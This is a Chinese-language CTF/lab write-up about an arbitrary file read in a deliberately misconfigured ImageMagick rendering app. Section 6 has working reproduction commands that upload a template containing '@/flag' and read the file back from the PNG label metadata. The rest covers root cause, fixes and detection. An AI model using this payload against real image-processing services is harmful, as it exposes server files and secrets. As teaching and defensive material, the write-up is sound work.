# 35 滤镜模板（Darkroom Studio）WriteUp

## 1. 关卡信息

- 系统：Darkroom Studio（摄影后期工作台，暗色界面）
- 栈：Ruby 3.1 + mini_magick 5.4.1 + ImageMagick 6.9.11-60（Debian bookworm），librsvg2-bin 提供 SVG 渲染委托
- 镜像：upload-labs-next/darkroom-35:1；主容器 18635，安全策略对照容器 18636（均仅 127.0.0.1）
- flag：环境变量 LAB_FLAG 写入容器 /flag（root 444，无换行）
- 机制依据：ImageMagick 的 `@file` 间接读取在 `-annotate` / `-set label` 参数展开（InterpretImageProperties）中生效，防御依赖 policy.xml 的 `<policy domain="path" rights="none" pattern="@*"/>`；研究台账记为 Active Storage CVE-2026-122006（CVE 记录本次未能逐字核验，见第 9 节）

## 2. 环境与启动

```bash
cd upload-labs-next
docker compose -f systems/darkroom-studio/levels/35-filter-template/docker/docker-compose.yaml up -d --build
# 测试（含构建）：
LAB_PORT=18635 LAB_TIGHT_PORT=18636 bash systems/darkroom-studio/levels/35-filter-template/checks/solve.sh
```

同一镜像两个容器：`LAB_POLICY=open`（主容器，自定义宽松策略 policy/open.xml）与 `LAB_POLICY=tight`（对照容器，policy/tight.xml，含 `@*` 与 URL/MVG/MSL coder 限制）。策略文件在入口脚本覆盖 /etc/ImageMagick-6/policy.xml。注意：ImageMagick 会合并多个搜索位置的 policy.xml，只改环境变量 MAGICK_CONFIGURE_PATH 不能移除发行版默认策略（实测结论）。

## 3. 业务链路

1. `/` 作品墙（种子示例照片）；2. `/works` 作品管理（上传 PNG / JPG / SVG）；
3. `/templates` 滤镜模板库（模板 = JSON：name / overlay 叠加文字 / credit 署名）；
4. 模板详情页选作品「生成滤镜预览」→ POST `/render`；5. `/jobs` 渲染任务（完成/失败、下载预览）；
6. `/previews/<id>.png` 下载预览。

渲染管线（src/darkroom.rb 第 73–90 行）：convert 作品 → 缩放 → 叠加文字（annotate overlay）→ 署名写入 label 元数据（-set label credit）→ 预览 PNG。

## 4. 相关源码

- `systems/darkroom-studio/levels/35-filter-template/src/darkroom.rb`
  - 第 73 行 `render_preview()`：mini_magick 组装 convert 调用；第 84 行 annotate 叠加文字、第 86 行 -set label 署名
  - 第 339 行 `handle_upload_template()`：仅校验 JSON 结构与字段类型，字段值原样进入渲染参数
  - 第 360 行 `handle_render()`：渲染失败只登记通用状态，不回显引擎报错
- `policy/open.xml`（主容器，无 `@*` 限制）与 `policy/tight.xml`（对照容器）

## 5. 根因

ImageMagick 在属性展开（InterpretImageProperties）中把 `@<路径>` 形式的参数替换为该文件内容：`-annotate "@/flag"` 会把 /flag 的文字绘制进图像，`-set label "@/flag"` 会把文件内容原样写入 PNG 的 label 元数据。应用把模板字段未做过滤地传入这两个参数（darkroom.rb 第 84、86 行），且主容器自定义策略缺少 `@*` 路径限制，模板字段因此越过了「模板只是文本参数」这条边界，变成任意文件读取。

## 6. 复现步骤

```bash
BASE=http://127.0.0.1:18635
printf '%s' '{"name":"night-lookup","overlay":"@/flag","credit":"@/flag"}' > /tmp/tpl.json
loc=$(curl -s -o /dev/null -w "%{redirect_url}" -F "file=@/tmp/tpl.json" $BASE/templates/upload)
tid=${loc##*id=}
curl -s -X POST --data-urlencode "work_id=seed-dune.png" --data-urlencode "template_id=$tid" $BASE/render
pv=$(curl -s $BASE/jobs | grep -oE '/previews/[0-9-]+\.png' | head -1)
curl -sO "$BASE$pv"
# 元数据通道（逐字符）：
identify -format '%l' ${pv##*/}      # 输出 /flag 内容
# 可见通道：预览图中直接绘有标记文字，可用图像比对验证
```

对照容器（18636）：同一模板渲染失败、无预览产出；容器内直接执行 `convert photo.png -set label "@/flag" x.png` 返回「not allowed by the security policy」。对照容器正常模板渲染不受影响。

## 7. flag 获取与验证

两条独立通道，checks/solve.sh 均做断言：

1. 下载预览的 label 元数据与期望 flag **逐字符比对**（cmp）；
2. 预览图像与容器内同参数字面量渲染结果 **compare -metric AE = 0**（可见绘制通道，同版本同字体，确定性）；
3. 另以 `@/etc/hostname` 模板证明任意文件读取（label 去尾部换行后等于容器 hostname）。

## 8. 修复建议

1. policy.xml 启用 `<policy domain="path" rights="none" pattern="@*"/>`，并按需关闭 URL/HTTP/HTTPS/MVG/MSL coder（对照容器即此配置）；
2. 应用层拒绝以 `@` 开头的模板字段值，或改用 RMagick 等 API 传参而非命令行属性展开路径；
3. 渲染用户最小权限，/flag 类标记文件不应对渲染用户可读；
4. 升级 ImageMagick 并审计 delegates.xml 中的外部命令。

## 9. 与真实来源的差异声明

- 研究台账锚点为 Active Storage CVE-2026-122006；本次未能取得该 CVE 记录原文（检索不可用），**不声称真实 CVE 复现**。实现的是 ImageMagick `@` 间接读取 + 策略缺失这一真实存在且可实测的机制语义；
- 本实现不使用 Rails / Active Storage，为 Ruby + mini_magick 的业务自建；按规格要求，不声称 Ruby 解析 SVG 自身可执行（SVG 经 librsvg2 委托正常渲染，属正常业务）；
- Debian 发行版默认 policy 已含 `@*` 限制，本关主容器的「自定义宽松策略」是刻意的错误配置，writeup 与页面均不掩饰这一点；对照容器为收紧策略；
- 期间另实测：Debian 6.9.11-60 已修补 MVG fill-url 命令执行（CVE-2016-3714 类载荷不再执行）、MSL 读取在该构建上崩溃（不可用作考点）、policy.xml 多位置合并加载。

## 10. 检测与防御视角

- 审计所有进入图像处理命令行的用户可控参数，`@`、`label:`、`caption:`、`msl:` 前缀应视为危险；
- 渲染节点应使用最小 policy（白名单 coder），并对 `-annotate` / `-set` 参数做转义或长度/字符白名单；
- 监控渲染进程中异常文件读取（/flag、/etc 下非字体文件）。
